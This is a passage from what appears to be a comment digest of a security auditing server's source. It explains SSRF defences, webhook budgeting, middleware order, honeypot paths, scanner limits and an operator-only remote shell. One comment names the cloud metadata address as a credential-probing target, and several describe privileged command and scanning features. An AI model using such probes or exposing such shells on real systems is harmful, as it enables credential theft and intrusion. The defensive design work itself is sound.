// exactly like a clean host, which is the worst failure a security tool
```

**Line 200** 

```
// has.
```

**Line 225** 

```
// Ranked by expected loss, exactly like every other finding in the
```

**Line 226** 

```
// product. A scan result that bypassed the ranking would be a second,
```

**Line 227** 

```
// unmeasured product wearing the same interface.
```

**Line 230** 

```
// The tool's own words, so an operator can check the parsing rather than
```

**Line 231** 

```
// trusting it. Truncated, because a full-port XML document is large and
```

**Line 232** 

```
// this is a diagnostic rather than the result.
```

## src/server/07-routes/url-scan.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.2  POST /api/url-scan - fetch a page and its scripts for auditing
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Fetches a URL's HTML, pulls out inline scripts, follows up to three
 *    external script sources, and returns the lot as one auditable payload.
 *
 *  THE DANGEROUS PART
 *    This route makes the SERVER fetch a URL the USER chose. That is the
 *    definition of SSRF, so every fetch here goes through safeFetch (3.3),
 *    which resolves DNS and revalidates every redirect hop. Never call plain
 *    fetch() in this file.
 *
 *  WHY AN SSRF ATTEMPT EARNS A STRIKE
 *    Typing a bad URL gets a 400. Pointing at 169.254.169.254 is not a typo -
 *    it is someone probing for cloud credentials, so it gets a 403 and a
 *    strike (3.1).
 *
 *  THE CAPS ARE DELIBERATE
 *    200 KB of HTML, 3 external scripts, 50 KB each, 10-second timeout. A
 *    hostile page could otherwise stream forever, and every byte fetched
 *    becomes input tokens someone pays for.
 */
```

**Line 47** 

```
// --- 1. Is this URL safe to fetch at all? ----------------------------
```

**Line 62** 

```
// --- 2. Fetch the page, with a timeout -------------------------------
```

**Line 85** 

```
// --- 3. Inline scripts -----------------------------------------------
```

**Line 94** 

```
// --- 4. External scripts, first-party only ---------------------------
```

**Line 95** 

```
// CDN and analytics bundles are huge, third-party, and not what the user
```

**Line 96** 

```
// asked to audit - skipping them saves tokens and noise.
```

**Line 115** 

```
// One unreachable script must not fail the whole scan.
```

**Line 119** 

```
// --- 5. Assemble one auditable payload -------------------------------
```

## src/server/07-routes/webhook.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  7.4  POST /api/webhook - audit a GitHub push automatically
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    GitHub calls this on a push or a pull request. The route verifies the
 *    signature, then dispatches: a pull request is audited and reviewed
 *    (6.8), a push is queued.
 *
 *  WHY THE RAW BODY MATTERS (a real bug)
 *    The signature is an HMAC over the EXACT BYTES GitHub sent. A global JSON
 *    parser would consume the stream and hand this route a parsed object,
 *    which cannot be re-hashed - so verification threw on every webhook.
 *    8.1 therefore skips the JSON parser for this one path, and the route
 *    declares express.raw itself.
 *
 *  WHY THE RESPONSE IS SENT BEFORE THE WORK IS QUEUED
 *    GitHub times webhooks out in about 10 seconds. Acknowledge first, then
 *    queue; GitHub is no longer listening by the time anything is audited.
 *
 *  WHY IT QUEUES RATHER THAN AUDITING
 *    Because this route used to call runAudit directly, and runAudit spends
 *    money without consulting the budget - that is the caller's job. So
 *    every push spent OUTSIDE the monthly ceiling, and recorded nothing.
 *    Section 5 below has the full account. The worker is now the only thing
 *    that runs an audit asynchronously, so there is one place where the
 *    hold, the settle and the persistence live.
 *
 *  TWO EVENTS, AND THEY ARE HANDLED DIFFERENTLY ON PURPOSE
 *    pull_request  the valuable one. Audited before the merge, on the diff,
 *                  with comments on the changed lines and a commit status.
 *                  Runs inline (6.8), because somebody is waiting: a pull
 *                  request with no result yet gets merged without one.
 *
 *    push          after the merge. Still worth recording, nobody is
 *                  waiting, so it is queued and the worker spreads it out.
 *
 *  EDIT THIS ROUTE WHEN
 *    - you want to handle events other than push and pull_request
 *    - the auditable file extensions change
 */
```

**Line 64** 

```
// --- 1. Verify the signature over the raw bytes ------------------------
```

**Line 80** 

```
// --- 2. Which event is this? -------------------------------------------
```

**Line 83** 

```
// PULL REQUESTS ARE THE VALUABLE ONES.
```

**Line 84** 

```
//   A push on the default branch arrives after the merge. Reporting a
```

**Line 85** 

```
//   committed credential then is still worth doing, but the moment to have
```

**Line 86** 

```
//   said it was while somebody could decide not to merge. 6.8 audits the
```

**Line 87** 

```
//   pull request and comments on the changed lines.
```

**Line 109** 

```
// Acknowledge inside GitHub's ten second timeout, then do the work.
```

**Line 136** 

```
// --- 3. Which files changed, and which of them are source? -------------
```

**Line 150** 

```
// --- 4. Fetch their contents -------------------------------------------
```

**Line 155** 

```
// The path is kept ALONGSIDE the body rather than pasted into it. It has
```

**Line 156** 

```
// to reach the job as sourceLabel: the fingerprint includes the path, and
```

**Line 157** 

```
// the dependency scan is triggered by the filename. A banner line inside
```

**Line 158** 

```
// the payload gives neither, and costs tokens.
```

**Line 169** 

```
// A file we cannot fetch is skipped, not fatal.
```

**Line 176** 

```
// --- 5. Acknowledge NOW, queue the work --------------------------------
```

**Line 177** 

```
//
```

**Line 178** 

```
// THIS USED TO CALL runAudit DIRECTLY, AND THAT WAS A REAL DEFECT.
```

**Line 179** 

```
//
```

**Line 180** 

```
//   runAudit talks to the provider. It does not take a budget hold, does
```

**Line 181** 

```
//   not settle one, and does not record anything. The audit route and the
```

**Line 182** 

```
//   queue worker both wrap it in acquireBudget / settleBudget; this route
```

**Line 183** 

```
//   did neither.
```

**Line 184** 

```
//
```

**Line 185** 

```
//   So every push to a watched repository spent money OUTSIDE the monthly
```

**Line 186** 

```
//   ceiling. The cap that migration 110 exists to enforce - the one with a
```

**Line 187** 

```
//   race condition proved closed and a script to demonstrate it - was
```

**Line 188** 

```
//   simply not consulted on this path. Anyone able to push, or to replay a
```

**Line 189** 

```
//   signed payload, could spend without limit, and the ledger would show
```

**Line 190** 

```
//   none of it. A ceiling with an unguarded door is not a ceiling.
```

**Line 191** 

```
//
```

**Line 192** 

```
//   It also recorded nothing: no inspection row, no weaknesses, no
```

**Line 193** 

```
//   fingerprints. Webhook findings never appeared in history or search,
```

**Line 194** 

```
//   and could not be recognised on a later push.
```

**Line 195** 

```
//
```

**Line 196** 

```
// THE FIX IS NOT TO COPY THE BUDGET CODE HERE.
```

**Line 197** 

```
//   Three call sites each doing their own hold, settle and release is
```

**Line 198** 

```
//   three places for the next one to be forgotten - which is exactly how
```

**Line 199** 

```
//   this happened. The queue worker already does all of it correctly, so
```

**Line 200** 

```
//   this route now enqueues and lets the worker be the only thing that
```

**Line 201** 

```
//   spends money asynchronously.
```

**Line 202** 

```
//
```

**Line 203** 

```
//   Enqueuing brings the rest for free: retries with backoff, a
```

**Line 204** 

```
//   concurrency limit so twenty changed files are not twenty simultaneous
```

**Line 205** 

```
//   provider calls, the content-addressed cache, and persistence with
```

**Line 206** 

```
//   fingerprints.
```

**Line 207** 

```
//
```

**Line 208** 

```
// ONE JOB PER FILE, NOT ONE FOR ALL OF THEM.
```

**Line 209** 

```
//   The old version concatenated every file into a single payload with no
```

**Line 210** 

```
//   source label. That made findings unattributable to a file, degraded
```

**Line 211** 

```
//   every fingerprint (the path is part of the identity), and meant a
```

**Line 212** 

```
//   lockfile was never recognised as one, so dependency scanning could
```

**Line 213** 

```
//   never trigger.
```

**Line 231** 

```
// The path, so the finding can be attributed, the fingerprint is
```

**Line 232** 

```
// stable across pushes, and a lockfile is recognised as one.
```

**Line 241** 

```
// No queue means no database, and without the worker there is no
```

**Line 242** 

```
// budgeted path to run this on. Refusing is the correct outcome: the
```

**Line 243** 

```
// alternative is what this route used to do, which is spend money the
```

**Line 244** 

```
// ceiling never saw.
```

## src/server/08-app/banner.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  8.2  STARTUP BANNER - what this process actually decided
 * ===========================================================================
 *
 *  WHY THIS EARNS ITS PLACE
 *    Almost every setting here has a default, so what is RUNNING and what is
 *    in your .env can differ - and when they do, nothing else tells you.
 *
 *    This has caught real bugs in this project: a banner reading
 *    "AI provider : anthropic" when .env said qwen is what revealed that
 *    dotenv was never imported, and later that a stale process was still
 *    holding the port. Print the resolved configuration, not the intended one.
 */
```

**Line 60** 

```
/**
 * The addresses this process is actually reachable on.
 *
 *  WHY THE BANNER ENUMERATES INTERFACES
 *    Two reasons, and they pull in opposite directions, which is why both are
 *    worth printing.
 *
 *    The useful one: connecting from a second machine needs an address, and
 *    "what is my Kali box's IP" is a question people go and look up. The
 *    server already knows.
 *
 *    The uncomfortable one: on 0.0.0.0 these are exactly the addresses OTHER
 *    people on that network can reach, over plain HTTP, including the login
 *    form. Printing them makes the exposure concrete rather than theoretical
 *    - "reachable on 10.5.12.88" is a different sentence from "binds to all
 *    interfaces", and it is the same sentence.
 */
```

**Line 97** 

```
// Not a warning when it is deliberate, and always a warning when it is
```

**Line 98** 

```
// not obvious. Session cookies and bearer tokens cross this network in
```

**Line 99** 

```
// the clear, so anybody on the same wifi can read them.
```

**Line 110** 

```
// Not "Supabase JWT" any more. Phase 2 replaced it with argon2id and a
```

**Line 111** 

```
// sessions table this project owns, and a banner that names a dependency
```

**Line 112** 

```
// the server no longer has is worse than no banner: the first thing an
```

**Line 113** 

```
// operator does with a login problem is read this line.
```

**Line 114** 

```
// THE DATABASE BELONGS ON THE AUTH ROW, NOT SOMEWHERE FURTHER DOWN.
```

**Line 115** 

```
//
```

**Line 116** 

```
//   Accounts and sessions are Postgres tables (phase 2). With no
```

**Line 117** 

```
//   DATABASE_URL there is no analyst table to look an email up in, so every
```

**Line 118** 

```
//   login returns 503 and nothing else in this banner hints at why.
```

**Line 119** 

```
//
```

**Line 120** 

```
//   The old line read "argon2id sessions + 1 allowlisted operator(s)" on a
```

**Line 121** 

```
//   server where logging in was impossible, which is the precise failure
```

**Line 122** 

```
//   the note above warns about: the first thing anybody does with a login
```

**Line 123** 

```
//   problem is read this line, and it was reassuring them.
```

**Line 131** 

```
// A challenge that is off looks exactly like a challenge that nobody has
```

**Line 132** 

```
// tripped, which is why it is stated rather than left to be inferred (3.16).
```

**Line 155** 

```
// AUDIT_MODEL AND THE LADDER CAN DISAGREE, AND NOTHING ELSE WOULD SAY SO.
```

**Line 156** 

```
//
```

**Line 157** 

```
//   They are read by different callers. scripts/evaluate.ts measures
```

**Line 158** 

```
//   OPERATOR_MODEL directly, while the audit route and the queue pick from
```

**Line 159** 

```
//   MODEL_LADDER (6.1) - and MODEL_LADDER has its own default, so leaving
```

**Line 160** 

```
//   it blank does not make it follow AUDIT_MODEL.
```

**Line 161** 

```
//
```

**Line 162** 

```
//   Set AUDIT_MODEL=deepseek-v4-pro and forget the ladder, and the
```

**Line 163** 

```
//   evaluation measures DeepSeek while every real audit is served by Qwen.
```

**Line 164** 

```
//   Both halves work. The published precision figure simply describes a
```

**Line 165** 

```
//   model the application does not run, and nothing anywhere reports a
```

**Line 166** 

```
//   problem - which makes it the most expensive kind of quiet.
```

**Line 167** 

```
//   AN EMPTY LADDER IS NOT A MISMATCH, and warning about it would be
```

**Line 168** 

```
//   crying wolf. selectModel() returns OPERATOR_MODEL when the ladder is
```

**Line 169** 

```
//   empty (6.1), so leaving MODEL_LADDER blank is the configuration where
```

**Line 170** 

```
//   the two CANNOT disagree. Only a populated ladder that omits the audit
```

**Line 171** 

```
//   model is the trap. Caught by testing the warning rather than trusting
```

**Line 172** 

```
//   it - the first version fired on the safe case.
```

**Line 186** 

```
// AN UNTABULATED MODEL IS PRICED AT THE MOST EXPENSIVE RATE IN THE TABLE.
```

**Line 187** 

```
//
```

**Line 188** 

```
//   That is the safe direction to be wrong in - a model nobody priced must
```

**Line 189** 

```
//   never UNDER-charge a budget - but it is still wrong, and it is wrong
```

**Line 190** 

```
//   silently. Swapping AUDIT_MODEL to a model that is not in PRICING makes
```

**Line 191** 

```
//   the budget drain several times faster than the real cost, and audits
```

**Line 192** 

```
//   then start being refused for a ceiling that was never actually
```

**Line 193** 

```
//   reached. The symptom looks like a bug in the governor.
```

**Line 194** 

```
//
```

**Line 195** 

```
//   Nothing said so until somebody switched to DeepSeek and had to be told
```

**Line 196** 

```
//   in a chat window. Now the banner says it, at the moment it becomes
```

**Line 197** 

```
//   true, beside the model it is true about.
```

**Line 226** 

```
// THE BANNER SAYS WHAT THIS MACHINE MAY POINT A SCANNER AT.
```

**Line 227** 

```
//
```

**Line 228** 

```
//   Scanning a host you do not own can be a criminal offence, and the
```

**Line 229** 

```
//   realistic mistake is a typo rather than malice. Printing the permitted
```

**Line 230** 

```
//   set at startup means an operator sees a widened boundary at the moment
```

**Line 231** 

```
//   they widen it, instead of discovering it from somebody else's abuse
```

**Line 232** 

```
//   report.
```

## src/server/08-app/create-app.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  8.1  THE ASSEMBLY - middleware order is the security design
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Builds the Express app: middleware first, in a deliberate order, then the
 *    routes, then the front end.
 *
 *  READ THE ORDER BELOW AS A DESIGN DOCUMENT
 *    Middleware runs top to bottom, and each layer can end the request. The
 *    order is chosen so the CHEAPEST refusals happen first:
 *
 *      1. requestId     stamp it so every later log line ties together
 *      2. headers       tell the browser what it may do
 *      3. health        the probe, ABOVE the IP controls - see below
 *      4. cors          answer preflights before doing any work
 *      5. ipGuard       already blocked? Map lookup, microseconds
 *      6. uaGuard       announces itself as a scanner? one regex
 *      7. json parser   now, and only now, spend effort reading the body
 *      8. honeypot      asked for a trap path? block outright
 *      9. routes        the actual work
 *
 *    Moving the AI call earlier in that list would mean paying for requests
 *    that layer 5 was about to reject.
 *
 *  THE SECOND EXCEPTION - /health sits above the IP controls
 *    Layer 3 is deliberately in front of layers 5 and 6. A container health
 *    probe polls constantly from one address, so the rate limiter and the
 *    reputation system would eventually block it, /health would start
 *    failing, and Docker would restart a healthy container on a loop. It is
 *    safe up there because the route accepts no input at all. See 7.11.
 *
 *  THE ONE EXCEPTION - the webhook's raw body
 *    Layer 6 SKIPS /api/webhook. That route verifies an HMAC over the exact
 *    bytes GitHub signed, and a JSON parser would consume them first, leaving
 *    a parsed object that cannot be re-hashed. This used to break every
 *    webhook. See 7.4.
 *
 *  EDIT THIS FILE WHEN
 *    - you add a route (register it below, and pick its guards deliberately)
 *    - you add middleware (think hard about WHERE in the order it belongs)
 */
```

**Line 93** 

```
// -------------------------------------------------------------------------
```

**Line 94** 

```
// 8.1.1  How many proxies to believe
```

**Line 95** 

```
// -------------------------------------------------------------------------
```

**Line 96** 

```
// Every IP-based control (rate limit, block list, honeypot) trusts req.ip,
```

**Line 97** 

```
// which is only correct when this matches the real number of proxy hops in
```

**Line 98** 

```
// front of the app. Trusting a hop that is not there lets a client set
```

**Line 99** 

```
// X-Forwarded-For and choose its own identity - defeating all of them at
```

**Line 100** 

```
// once. Default 0 (direct connection); deployments behind a proxy opt in.
```

**Line 103** 

```
// -------------------------------------------------------------------------
```

**Line 104** 

```
// 8.1.2  Middleware, cheapest refusal first
```

**Line 105** 

```
// -------------------------------------------------------------------------
```

**Line 106** 

```
// Wire the durable event sink. 02-observability and 02-data are siblings
```

**Line 107** 

```
// and neither imports the other, so this - the top layer, whose job is
```

**Line 108** 

```
// composing the pieces - is where they meet.
```

**Line 111** 

```
// Start consuming queued audits. Failing to start the worker must NOT stop
```

**Line 112** 

```
// the server: synchronous audits, history, search and everything else keep
```

**Line 113** 

```
// working, and only the batch endpoint is affected. A queue is a feature,
```

**Line 114** 

```
// not a prerequisite.
```

**Line 131** 

```
// ABOVE EVERY IP CONTROL, ON PURPOSE.
```

**Line 132** 

```
//
```

**Line 133** 

```
// The infrastructure's health probe is the most repetitive caller this
```

**Line 134** 

```
// server will ever have. Behind the rate limiter and the reputation system
```

**Line 135** 

```
// it would strike itself out, start failing, and make Docker restart a
```

**Line 136** 

```
// perfectly healthy container - for ever. 7.11 has the full sequence.
```

**Line 137** 

```
//
```

**Line 138** 

```
// It is safe this high because it takes no input: no body, no parameters
```

**Line 139** 

```
// that reach a query, no authentication, and one trivial timed SELECT.
```

**Line 146** 

```
// The byte ceiling sits above the character cap on purpose (see
```

**Line 147** 

```
// JSON_BODY_LIMIT_BYTES in 1.2): a max-size audit must reach the route so it
```

**Line 148** 

```
// can answer with the specific character-limit message, rather than being
```

**Line 149** 

```
// cut off here with a generic "entity too large".
```

**Line 157** 

```
// -------------------------------------------------------------------------
```

**Line 158** 

```
// 8.1.3  Routes - each with the guards it needs, and no more
```

**Line 159** 

```
// -------------------------------------------------------------------------
```

**Line 164** 

```
// The audit-family limiter exempts operators: the request-count cap is an
```

**Line 165** 

```
// anonymous abuse guard, and an operator running a batch of their own files
```

**Line 166** 

```
// should not be throttled by it (their spend is bounded by the budget, 6.2).
```

**Line 169** 

```
// Resolve a service token (5.4) before any gate runs, so each gate below
```

**Line 170** 

```
// knows whether it is looking at a program or a person. An absent token is
```

**Line 171** 

```
// not an error here; an INVALID one is refused immediately, because a
```

**Line 172** 

```
// revoked token silently falling back to demo limits would make revocation
```

**Line 173** 

```
// look broken to the operator who performed it.
```

**Line 176** 

```
// Analysis: a scoped token, or an operator, or - when PUBLIC_DEMO is on -
```

**Line 177** 

```
// an anonymous visitor on the smaller limits.
```

**Line 178** 

```
//
```

**Line 179** 

```
// THE CAPTCHA SITS AFTER THE GATE, NOT BEFORE IT, and the order is the
```

**Line 180** 

```
// whole design (3.16). requireScopeOrSession decides WHO this is and sets
```

**Line 181** 

```
// req.isPublic; requireHumanIfPublic then challenges only anonymous demo
```

**Line 182** 

```
// traffic. Reversing them would make an operator solve a puzzle to audit
```

**Line 183** 

```
// their own file, and would challenge service tokens, which cannot render
```

**Line 184** 

```
// a widget at all.
```

**Line 200** 

```
// Batch: accepted and queued, never performed inline. See 7.10.
```

**Line 205** 

```
// A batch is many audits, so it is the most expensive thing an anonymous
```

**Line 206** 

```
// visitor can ask for and the last one that should be unchallenged.
```

**Line 217** 

```
// Budget position. Read-only, and cheap, but it reports spend, so it is
```

**Line 218** 

```
// scoped rather than public.
```

**Line 226** 

```
// Authentication. Login is rate limited hard: it is the one endpoint where
```

**Line 227** 

```
// guessing is the attack, and every failure also earns a strike (3.1).
```

**Line 228** 

```
//
```

**Line 229** 

```
// Login is challenged for EVERYBODY, since there is no session yet to tell
```

**Line 230** 

```
// an operator apart from a credential-stuffing list - which is precisely
```

**Line 231** 

```
// the traffic this is here to price out.
```

**Line 241** 

```
// Log ingestion (7.12): the door a SIEM is built around. A service token
```

**Line 242** 

```
// with events:ingest, or an operator - never anonymous, because a stranger
```

**Line 243** 

```
// who can write events can bury a real incident under noise. The scope is
```

**Line 244** 

```
// machine-appropriate (a log shipper is an agent by definition), unlike
```

**Line 245** 

```
// execute and scan which are human-only.
```

**Line 253** 

```
// Detections (7.14): the alerts correlated from those events. A READ over the
```

**Line 254** 

```
// same events, so a read scope suffices - unlike the write above. Summarises
```

**Line 255** 

```
// who attacked whom, so it is operator/token, never anonymous.
```

**Line 263** 

```
// History. Read-only and scoped: past findings are the product, not a demo.
```

**Line 283** 

```
// Privileged: runs programs on the host.
```

**Line 284** 

```
//
```

**Line 285** 

```
// rejectBearer comes FIRST and refuses any service token outright. No scope
```

**Line 286** 

```
// permits command execution (5.3) and migration 140 will not store a token
```

**Line 287** 

```
// claiming one - this is the third lock, at the door, because the cost of
```

**Line 288** 

```
// the other two being wrong is remote code execution and the cost of this
```

**Line 289** 

```
// line is nothing.
```

**Line 290** 

```
//
```

**Line 291** 

```
// requireOperator then demands a human session, in EVERY mode.
```

**Line 300** 

```
// Privileged: sends packets to other machines.
```

**Line 301** 

```
//
```

**Line 302** 

```
// The same three locks as /api/execute, for the same reasons, and they are
```

**Line 303** 

```
// repeated rather than shared because a helper that applied them would be
```

**Line 304** 

```
// a helper somebody could forget to call. rejectBearer first: no MCP or CI
```

**Line 305** 

```
// token may ever start a scan, whatever scopes it carries.
```

**Line 314** 

```
// Privileged: reads this machine's own configuration and produces a map of
```

**Line 315** 

```
// where it is weak. Sends no packets anywhere, but the report is sensitive,
```

**Line 316** 

```
// so it takes the same three door-locks as /api/scan - rejectBearer first,
```

**Line 317** 

```
// then a human operator - repeated rather than shared, per 7.9. The feature
```

**Line 318** 

```
// switch and the fixed, input-free probe set are enforced inside 7.13.
```

**Line 327** 

```
// Machine-to-machine: authenticated by HMAC, so it needs the raw body.
```

**Line 335** 

```
// Read-only. Both decide internally how much to reveal to whom.
```

**Line 339** 

```
// -------------------------------------------------------------------------
```

**Line 340** 

```
// 8.1.4  The front end
```

**Line 341** 

```
// -------------------------------------------------------------------------
```

**Line 343** 

```
// IMPORTED HERE, NOT AT THE TOP OF THE FILE.
```

**Line 344** 

```
//
```

**Line 345** 

```
// Vite is a devDependency. A production image installs with
```

**Line 346** 

```
// `npm ci --omit=dev`, so the package is genuinely absent from the
```

**Line 347** 

```
// deployed filesystem - and a static `import ... from "vite"` is resolved
```

**Line 348** 

```
// when this MODULE loads, not when this BRANCH runs. The server would
```

**Line 349** 

```
// fail to boot with ERR_MODULE_NOT_FOUND before a single line of
```

**Line 350** 

```
// production code executed, and the message would name vite, which is the
```

**Line 351** 

```
// one thing production is deliberately not using.
```

**Line 352** 

```
//
```

**Line 353** 

```
// A dynamic import inside the branch is only resolved if the branch is
```

**Line 354** 

```
// taken. This is the same rule as 1.1: a module may READ configuration at
```

**Line 355** 

```
// load time, but anything that ACTS on it belongs in a function.
```

**Line 358** 

```
// Vite in middleware mode gives hot reload without a second server.
```

**Line 368** 

```
// AN UNKNOWN /api PATH IS A 404, NOT A WEB PAGE.
```

**Line 369** 

```
//
```

**Line 370** 

```
//   The single-page fallback below returns index.html for anything it
```

**Line 371** 

```
//   does not recognise, which is correct for a browser and wrong for a
```

**Line 372** 

```
//   program: a mistyped endpoint answered 200 with HTML, so a client
```

**Line 373** 

```
//   parsing JSON failed on "<!doctype" and reported something that had
```

**Line 374** 

```
//   nothing to do with the actual mistake.
```

**Line 375** 

```
//
```

**Line 376** 

```
//   This sits ABOVE the fallback so it wins, and it is reached only when
```

**Line 377** 

```
//   no real route matched.
```

**Line 384** 

```
// Single-page app: any unmatched path returns index.html so client-side
```

**Line 385** 

```
// routing works on a hard refresh. The interface decides whether the path
```

**Line 386** 

```
// is a real screen or a typo, because only it knows the route list (C1.2).
```

**Line 395** 

```
// ---------------------------------------------------------------------------
```

**Line 396** 

```
// 8.1.5  The honeypot trap
```

**Line 397** 

```
// ---------------------------------------------------------------------------
```

**Line 398** 

```
// Requesting one of these paths is not a mistake - see 3.8. Block first, then
```

**Line 399** 

```
// answer with something plausible so the scanner logs a "success" and moves
```

**Line 400** 

```
// on, rather than learning it has been detected.
```

## src/server/08-app/listen.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  8.3  LISTEN - start the server, and explain the one error everyone hits
 * ===========================================================================
 *
 *  THE EADDRINUSE MESSAGE IS THE POINT OF THIS FILE
 *    A Sentinel left running from an earlier session keeps the port AND keeps
 *    serving the code and the environment it read at ITS boot. Editing .env
 *    and restarting then changes nothing you can see: the new process dies on
 *    this error, the browser still talks to the old one, and every request
 *    fails for a reason that was fixed hours ago.
 *
 *    Node's default output for this is an unhandled 'error' event and a stack
 *    trace, which says none of that. This cost more debugging time than any
 *    other single problem in the project, so the fix is printed instead.
 */
```

## src/server/08-app/shell-socket.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  8.5  OPERATOR SHELL SOCKET - a real terminal, for a trusted host
 * ===========================================================================
 *
 *  WHAT THIS IS
 *    A WebSocket at /api/shell that gives an authenticated operator an
 *    interactive PTY on the machine running this server: xterm.js in the browser
 *    talks to a real shell here, so vim, htop, tmux, ssh, sudo prompts and
 *    arrow keys all work. It is the free-form counterpart to the allowlisted
 *    scanner runner (7.3) - and the whole reason it is a separate, off-by-default
 *    switch (OPERATOR_SHELL_ENABLED), not an extension of that allowlist.
 *
 *  WHY THIS IS SAFE ENOUGH TO EXIST, AND WHERE IT IS NOT
 *    The rule the project will not break is WHO, not WHAT: command execution is
 *    never available to an anonymous or public caller. This socket keeps that.
 *    Before a single byte reaches a shell it checks, in order:
 *      1. OPERATOR_SHELL_ENABLED   the feature switch, off by default.
 *      2. a valid session cookie   resolved the same way every route resolves it.
 *      3. isOperatorEmail          on the ALLOWED_OPERATORS list (5.2).
 *    What it does NOT do is constrain the command, on purpose. So it belongs on
 *    a host the operator owns and reaches privately (a tailnet), never on a
 *    public origin. That is a deployment decision, stated in .env.example.
 *
 *  WHY node-pty IS OPTIONAL AND LAZY
 *    A PTY is a native addon. The production image ships no compiler (see the
 *    Dockerfile), so node-pty-prebuilt-multiarch is an optionalDependency loaded
 *    only when a shell actually opens - the image builds and boots with the
 *    shell off even if no prebuild matched, and the operator's own host (with the
 *    prebuild, or a toolchain) gets a working terminal.
 *
 *  EDIT THIS FILE WHEN
 *    - the shell path, auth, or the PTY lifecycle changes.
 */
```

**Line 46** 

```
/** Kill an idle shell so a forgotten tab does not hold a login for ever. */
```

**Line 49** 

```
/**
 * Minimal typing for the slice of node-pty we use. The package is an optional
 * dependency loaded at runtime, so there is no import to take types from.
 */
```

**Line 68** 

```
/** Resolve the caller from the upgrade request's cookie; only headers are read. */
```

**Line 81** 

```
/**
 * Attach the shell WebSocket to the HTTP server. A no-op when the feature is
 * off, so an instance that never sets the flag pays nothing and exposes nothing.
 */
```

**Line 91** 

```
// Only our path; leave every other upgrade (e.g. Vite HMR in dev) alone.
```

**Line 97** 

```
// Fail closed: no operator, no socket. 401 then drop the connection.
```

**Line 110** 

```
// Lazy, optional: absent on an image with no prebuild and no compiler.
```

**Line 135** 

```
// PTY output -> browser.
```

**Line 140** 

```
/* socket closing */
```

**Line 145** 

```
// Browser -> PTY. A message is either keystrokes or a JSON resize control.
```

**Line 150** 

```
// Control frame: {"resize":[cols,rows]} prefixed with a NUL so it never
```

**Line 151** 

```
// collides with real keystrokes the user types.
```

**Line 156** 

```
/* ignore a malformed control frame */
```

**Line 168** 

```
/* already gone */
```

## src/server/08-app/shutdown.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  8.4  SHUTDOWN - stopping without losing work or leaking money
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Catches SIGTERM and SIGINT, stops accepting new connections, lets
 *    in-flight work finish, closes the queue and the database, then exits.
 *
 *  WHY THIS FILE EXISTS AT ALL
 *    Until Phase 4 the server had no shutdown path, because nothing ever
 *    stopped it politely - a developer pressed Ctrl-C and Node died on the
 *    spot. Deployment changes that. `docker compose up -d` on a new image
 *    sends SIGTERM to the old container and waits ten seconds before SIGKILL,
 *    and that happens on EVERY deploy.
 *
 *    Node's default handler for SIGTERM is to exit immediately. So without
 *    this file, every deploy would kill requests mid-flight.
 *
 *  WHY THAT IS WORSE HERE THAN IN AN ORDINARY WEB APP
 *    Because of the ledger. An audit does this, in order:
 *
 *        1. hold    reserve the worst case in spend_window   (committed)
 *        2. call    the provider, which takes several seconds
 *        3. charge  settle what it actually cost, release the rest
 *
 *    Die during step 2 and step 1 has already committed. The hold is real
 *    money reserved against a cap, and the process that was going to release
 *    it no longer exists. Nothing is corrupted - the ledger is intact and the
 *    entries are honest - but the budget is now permanently smaller by the
 *    worst case of an audit that never happened. Do it once a deploy and the
 *    month's ceiling erodes with no bug anywhere to find.
 *
 *    Draining costs a few seconds and prevents that entirely.
 *
 *  WHY THERE IS A HARD DEADLINE
 *    Graceful cannot mean indefinite. Docker waits ten seconds, then sends
 *    SIGKILL, which is not catchable and gives none of the cleanup below a
 *    chance to run. A shutdown that has not finished by our own deadline is
 *    hung, and exiting on our own terms - after closing the queue and the
 *    pool - is strictly better than being killed with them open.
 *
 *  WHY THE SECOND SIGNAL EXITS IMMEDIATELY
 *    An operator pressing Ctrl-C twice is not asking again, they are saying
 *    the drain is not working. Honour it.
 *
 *  EDIT THIS FILE WHEN
 *    - a new long-lived resource is opened at boot (close it here, in reverse
 *      order of how it was opened)
 */
```

**Line 57** 

```
/**
 * How long the whole drain may take.
 *
 * Docker's default grace period is 10s, so the default here is 8s: finish and
 * exit deliberately with two seconds to spare, rather than being SIGKILLed
 * halfway through closing the pool. compose sets stop_grace_period to match.
 */
```

**Line 68** 

```
/**
 * Register the signal handlers.
 *
 * Called from the entry point with the server returned by listen(), because
 * only the entry point knows about both.
 */
```

**Line 82** 

```
// The operator asked twice. They mean it.
```

**Line 90** 

```
// A timer, not an await. If any step below wedges, this still fires and the
```

**Line 91** 

```
// process still ends on our terms.
```

**Line 92** 

```
//
```

**Line 93** 

```
// unref() matters: a pending timer normally keeps Node alive, so without it
```

**Line 94** 

```
// a clean fast shutdown would sit here waiting for a deadline it has already
```

**Line 95** 

```
// beaten. It is only here to catch the slow case.
```

**Line 103** 

```
// 1. Stop accepting NEW connections. Existing ones keep running, which is
```

**Line 104** 

```
//    the entire point - close() is not "cut everyone off", it is "serve
```

**Line 105** 

```
//    who is already here and take nobody else".
```

**Line 108** 

```
// 1a. Stop the syslog listeners and flush the last accepted lines. Before
```

**Line 109** 

```
//     the database, because the flush writes them; a no-op when the
```

**Line 110** 

```
//     receiver was never enabled.
```

**Line 113** 

```
// 2. Stop the queue. This lets pg-boss finish the job it is holding and
```

**Line 114** 

```
//    put anything unstarted back, so another instance can pick it up.
```

**Line 115** 

```
//    Before the database, because it needs the database to do it.
```

**Line 118** 

```
// 3. Close the pool last. Everything above may still need a connection.
```

**Line 124** 

```
// Report and still exit. A failure to close a pool that is about to be
```

**Line 125** 

```
// discarded with the process is not worth staying alive over.
```

## src/services/auditService.ts

[Back to top](#table-of-contents)

**Line 2** 

```
/**
 * WHY THERE IS NO getAuthHeader ANY MORE
 *
 * The session used to be a token read from Supabase and attached by hand to
 * every request. It is now an HttpOnly cookie, which this code cannot read -
 * and does not need to, because the browser attaches it automatically.
 *
 * `credentials: "same-origin"` is what asks it to. fetch() does not send
